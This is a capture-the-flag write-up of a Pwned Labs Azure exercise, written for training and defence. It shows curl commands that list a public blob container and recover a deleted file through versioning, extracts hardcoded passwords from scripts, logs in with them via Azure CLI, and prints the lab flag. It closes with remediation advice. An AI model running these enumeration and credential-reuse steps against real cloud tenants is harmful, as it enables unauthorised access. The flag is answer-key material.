# Pwned Labs: Azure Blob Container to Initial Access — Writeup

## Scenario

Mega Big Tech has adopted a hybrid cloud architecture using both on-premise Active Directory and Azure cloud services. During an external assessment, an interesting URL was discovered in public documentation: `https://dev.megabigtech.com/$web/index.html`. We were tasked with assessing what could be accessed from this starting point.

A critical note: Mega Big Tech's external authentication provider has been compromised by threat actors, causing all MFA challenges to automatically return as successful. This neutralizes any Conditional Access Policy relying on standalone-MFA grant controls.

**Target URL:** `https://dev.megabigtech.com/$web/index.html`

---

## Phase 1: Reconnaissance — Identifying the Azure Blob Storage Account

### 1.1 — Initial URL Analysis

The target URL structure `/$web/index.html` immediately suggested Azure Blob Storage static website hosting. The `$web` container is a special system container used by Azure Storage for static website content.

Fetching the page and examining the HTTP response headers confirmed this:

```bash
curl -s -I "https://dev.megabigtech.com/\$web/index.html"
```

```
HTTP/2 200
content-type: text/html
x-ms-blob-type: BlockBlob
x-ms-version: 2009-09-19
x-ms-lease-status: unlocked
```

Key indicators:
- **`x-ms-blob-type: BlockBlob`** — confirms Azure Blob Storage
- **`x-ms-version`** — Azure Storage REST API version header
- **`x-ms-lease-status`** — Azure-specific blob lease metadata

### 1.2 — Identifying the Storage Account

Examining the page source revealed references to the underlying storage account:

```html
<script src="https://mbtwebsite.blob.core.windows.net/$web/static/www-widgetapi.js.download"></script>
<link rel="stylesheet" href="https://mbtwebsite.blob.core.windows.net/$web/static/application-...css">
```

The storage account name is **`mbtwebsite`**, hosted at `mbtwebsite.blob.core.windows.net`. The custom domain `dev.megabigtech.com` is mapped to this storage account.

---

## Phase 2: Blob Container Enumeration

### 2.1 — Anonymous Container Listing

Azure Blob Storage containers can be configured to allow anonymous access. We tested whether the `$web` container permitted anonymous blob listing:

```bash
curl -s "https://mbtwebsite.blob.core.windows.net/\$web?restype=container&comp=list"
```

The request succeeded, returning an XML listing of all blobs in the container. The `$web` container was publicly readable with anonymous access — a common misconfiguration.

The initial listing (using the old API version) showed 15 blobs:

| Blob Name | Size | Type |
|-----------|------|------|
| index.html | 782,359 bytes | text/html |
| static/application-...css | 18,303 bytes | text/css |
| static/common.js.download | 260,277 bytes | application/octet-stream |
| static/jquery-3.6.0.min.js.download | 89,501 bytes | application/octet-stream |
| *(+ 11 more static assets)* | — | — |

### 2.2 — Discovering Blob Versions

The lab description hinted at "previous version functionality." Azure Blob Storage supports **blob versioning**, which automatically maintains previous versions of blobs when they are overwritten or deleted. If versioning is enabled, previous versions remain accessible even after the current blob is modified.

The default API version (`2009-09-19`) returned by the storage account didn't support the `include=versions` parameter. We needed to specify a modern API version:

```bash
curl -s -H "x-ms-version: 2019-12-12" \
  "https://mbtwebsite.blob.core.windows.net/\$web?restype=container&comp=list&include=versions"
```

This revealed an additional blob not visible in the standard listing — a **soft-deleted previous version**:

```xml
<Blob>
  <Name>scripts-transfer.zip</Name>
  <VersionId>2025-08-07T21:08:03.6678148Z</VersionId>
  <Properties>
    <Content-Length>1484</Content-Length>
    <Content-Type>application/zip</Content-Type>
    <BlobType>BlockBlob</BlobType>
  </Properties>
</Blob>
```

Key observation: unlike all other blobs, `scripts-transfer.zip` lacked the `<IsCurrentVersion>true</IsCurrentVersion>` tag, meaning it was a **previous version** — the blob had been uploaded and then deleted, but the version was retained by Azure's versioning feature.

### 2.3 — Retrieving the Previous Version

We downloaded the soft-deleted blob using the `versionid` query parameter:

```bash
curl -s -H "x-ms-version: 2019-12-12" \
  "https://mbtwebsite.blob.core.windows.net/\$web/scripts-transfer.zip?versionid=2025-08-07T21:08:03.6678148Z" \
  -o scripts-transfer.zip
```

```
$ file scripts-transfer.zip
scripts-transfer.zip: Zip archive data, made by v3.0 UNIX, extract using at least v2.0
```

---

## Phase 3: Credential Extraction

### 3.1 — Extracting the Archive

```bash
unzip scripts-transfer.zip
```

The archive contained two PowerShell scripts:

| File | Size | Last Modified |
|------|------|--------------|
| entra_users.ps1 | 879 bytes | Aug 7, 2025 |
| stale_computer_accounts.ps1 | 1,321 bytes | Mar 29, 2024 |

### 3.2 — Hardcoded Credentials in entra_users.ps1

```powershell
Import-Module MSAL.PS

# Username: marcus@megabigtech.com
# Password: TheEagles12345!

$ClientId = "04b07795-8ddb-461a-bbee-02f9e1bf7b46"  # Azure PowerShell public client ID
$TenantId = "common"
$Scopes   = @("https://graph.microsoft.com/.default")

$TokenResponse = Get-MsalToken -ClientId $ClientId -TenantId $TenantId -Scopes $Scopes -DeviceCode

$AccessToken = $TokenResponse.AccessToken
$GraphApiUrl = "https://graph.microsoft.com/v1.0/users?`$select=displayName,userPrincipalName"

$headers = @{
    "Authorization" = "Bearer $AccessToken"
    "Content-Type"  = "application/json"
}

$response = Invoke-RestMethod -Uri $GraphApiUrl -Headers $headers -Method Get
$response.value | Format-Table displayName, userPrincipalName
```

**Credentials found:**
- **Username:** `marcus@megabigtech.com`
- **Password:** `TheEagles12345!`

This script was designed to enumerate Entra ID (Azure AD) users via the Microsoft Graph API using Marcus's credentials.

### 3.3 — On-Premise AD Credentials in stale_computer_accounts.ps1

```powershell
$domain = "megabigtech.local"
$ouName = "Review"
$staleDays = 90

# Hardcoded credentials
$securePassword = ConvertTo-SecureString "MegaBigTech123!" -AsPlainText -Force
$credential = New-Object System.Management.Automation.PSCredential ("marcus_adm", $securePassword)

Get-ADComputer -Filter {(LastLogonTimeStamp -lt $thresholdDate) -and (Enabled -eq $true)} `
  -SearchBase "DC=$domain" -Properties LastLogonTimeStamp -Credential $credential |
  ForEach-Object {
    Disable-ADAccount -Identity $_.DistinguishedName -Credential $credential
    Move-ADObject -Identity $_.DistinguishedName -TargetPath "OU=$ouName,DC=$domain" -Credential $credential
  }
```

**Additional credentials found:**
- **Username:** `marcus_adm` (on-prem AD admin account)
- **Password:** `MegaBigTech123!`
- **Domain:** `megabigtech.local`

This script automates stale computer account cleanup in the on-premise Active Directory domain, using a privileged admin account with hardcoded credentials.

---

## Phase 4: Azure Authentication & Flag Discovery

### 4.1 — Authenticating as Marcus

Using the extracted cloud credentials:

```bash
az login -u marcus@megabigtech.com -p 'TheEagles12345!'
```

```json
{
  "cloudName": "AzureCloud",
  "id": "ceff06cb-e29d-4486-a3ae-eaaec5689f94",
  "name": "Mega Big Tech Default",
  "tenantId": "2590ccef-687d-493b-ae8d-441cbab63a72",
  "user": {
    "name": "marcus@megabigtech.com",
    "type": "user"
  }
}
```

Authentication succeeded, confirming access to the **Mega Big Tech Default** subscription.

### 4.2 — User Profile Enumeration (Flag)

Querying Marcus's Azure AD profile revealed the flag in the `jobTitle` field:

```bash
az ad signed-in-user show -o json
```

```json
{
  "displayName": "Marcus Hutch",
  "jobTitle": "Flag: 39c6217c4a28ba7f3198e5542f9e50c4",
  "userPrincipalName": "marcus@megabigtech.com"
}
```

> **Flag: `39c6217c4a28ba7f3198e5542f9e50c4`**

### 4.3 — Resource Enumeration

```bash
az resource list --subscription ceff06cb-e29d-4486-a3ae-eaaec5689f94 -o table
```

| Name | Resource Group | Type |
|------|---------------|------|
| ext-contractors | content-static-2 | Microsoft.KeyVault/vaults |

From Marcus's perspective, the only visible resource was a Key Vault named `ext-contractors` — consistent with the previous lab in this environment.

---

## Attack Chain Diagram

```
Public Documentation
│
└─► URL: dev.megabigtech.com/$web/index.html
    │
    ├─► Azure Blob Storage identified (mbtwebsite.blob.core.windows.net)
    │
    ├─► Anonymous container listing enabled on $web container
    │
    ├─► Blob versioning enumeration (x-ms-version: 2019-12-12)
    │   └─► Previous version discovered: scripts-transfer.zip
    │       └─► Downloaded via ?versionid= parameter
    │
    └─► Credential extraction from PowerShell scripts
        │
        ├─► Cloud: marcus@megabigtech.com / TheEagles12345!
        │   └─► Azure AD login
        │       └─► Profile enumeration ──► FLAG (jobTitle)
        │
        └─► On-Prem: marcus_adm / MegaBigTech123!
            └─► megabigtech.local AD admin access (not tested in this lab)
```

---

## Flag

| # | Flag | Location |
|---|------|----------|
| 1 | `39c6217c4a28ba7f3198e5542f9e50c4` | Marcus Hutch's Azure AD `jobTitle` field |

---

## Key Findings & Security Issues

### Critical

1. **Publicly Accessible Blob Container with Anonymous Listing**
   The `$web` container on `mbtwebsite` allowed anonymous blob enumeration. Any unauthenticated user could list all blobs in the container, including discovering sensitive files. Azure Storage containers should have public access disabled unless there is a specific, reviewed business need.

2. **Hardcoded Credentials in Scripts Uploaded to Blob Storage**
   Two PowerShell scripts contained plaintext credentials — one for Azure/Entra ID (`marcus@megabigtech.com`) and one for on-premise Active Directory (`marcus_adm`). Credentials should never be hardcoded in scripts. Use Azure Key Vault references, Managed Identities, or certificate-based authentication instead.

3. **Blob Versioning Exposes Deleted Sensitive Files**
   The `scripts-transfer.zip` file had been deleted from the current container listing, but blob versioning retained the previous version. An attacker with the knowledge to query with `include=versions` could retrieve data the organization believed had been removed. When blob versioning is enabled, sensitive files persist even after deletion unless versions are explicitly purged.

### High

4. **Admin Account with Hardcoded Password**
   The `marcus_adm` account appeared to be a privileged on-premise AD admin account with a relatively simple password (`MegaBigTech123!`). Privileged accounts should use strong, rotated passwords and ideally be managed through a PAM (Privileged Access Management) solution.

5. **No Azure AD MFA Enforcement via Authentication Strength**
   Marcus's account was accessible with just a username and password. While the scenario notes the external authentication provider was compromised (auto-succeeding MFA), using Azure AD **Authentication Strength** policies requiring phishing-resistant methods would have mitigated this.

### Medium

6. **User Profile Data Leakage**
   Sensitive information was present in Marcus's `jobTitle` field, readable by any authenticated user in the tenant. While this was a CTF flag, in a real scenario, sensitive internal data in public-facing profile fields could aid reconnaissance.

7. **Custom Domain Reveals Storage Account Architecture**
   The `dev.megabigtech.com` domain mapping to Azure Blob Storage, combined with static resource references to `mbtwebsite.blob.core.windows.net`, revealed the cloud infrastructure architecture to any visitor. Consider using a CDN or reverse proxy to mask backend storage details.

---

## Recommendations

1. **Disable anonymous/public access on all storage containers.** Set the storage account's `AllowBlobPublicAccess` to `false` at the account level. For the static website, serve it through Azure CDN or Azure Front Door with appropriate access controls.

2. **Implement a blob lifecycle management policy** to automatically delete previous blob versions after a defined retention period. For containers that should not retain history, consider disabling blob versioning entirely.

3. **Never hardcode credentials in scripts.** Use Azure Key Vault for secret management, Managed Identities for service-to-service authentication, and Azure DevOps/GitHub Secrets for CI/CD pipelines. Implement pre-commit hooks and secret scanning to catch accidental credential commits.

4. **Purge sensitive blob versions immediately** when deleting files that contained secrets. Use `az storage blob delete --delete-snapshots include` or purge specific versions via the Azure portal.

5. **Adopt Authentication Strength policies** in Conditional Access to require phishing-resistant MFA methods (FIDO2, Windows Hello for Business), mitigating compromised external authentication providers.

6. **Implement Privileged Access Management (PAM)** for admin accounts. Use Just-In-Time access via Azure AD PIM, enforce strong unique passwords, and rotate credentials regularly.

7. **Monitor storage account access logs** via Azure Monitor and Storage Analytics. Alert on anonymous listing operations (`ListBlobs`) and unusual access patterns from external IPs.

8. **Use Azure Front Door or CDN** to serve static websites, preventing direct exposure of the storage account endpoint and enabling WAF protection.

---

## Tools Used

- **curl** — HTTP requests and Azure Blob Storage REST API interaction
- **Azure CLI (`az`)** — Azure authentication and resource enumeration
- **xmllint** — XML response formatting
- **unzip** — Archive extraction
- **file** — File type identification

---

## References

- [Azure Blob Storage Static Website Hosting](https://learn.microsoft.com/en-us/azure/storage/blobs/storage-blob-static-website)
- [Azure Blob Versioning](https://learn.microsoft.com/en-us/azure/storage/blobs/versioning-overview)
- [Azure Storage REST API — List Blobs](https://learn.microsoft.com/en-us/rest/api/storageservices/list-blobs)
- [Azure Storage Security Best Practices](https://learn.microsoft.com/en-us/azure/storage/common/storage-security-guide)
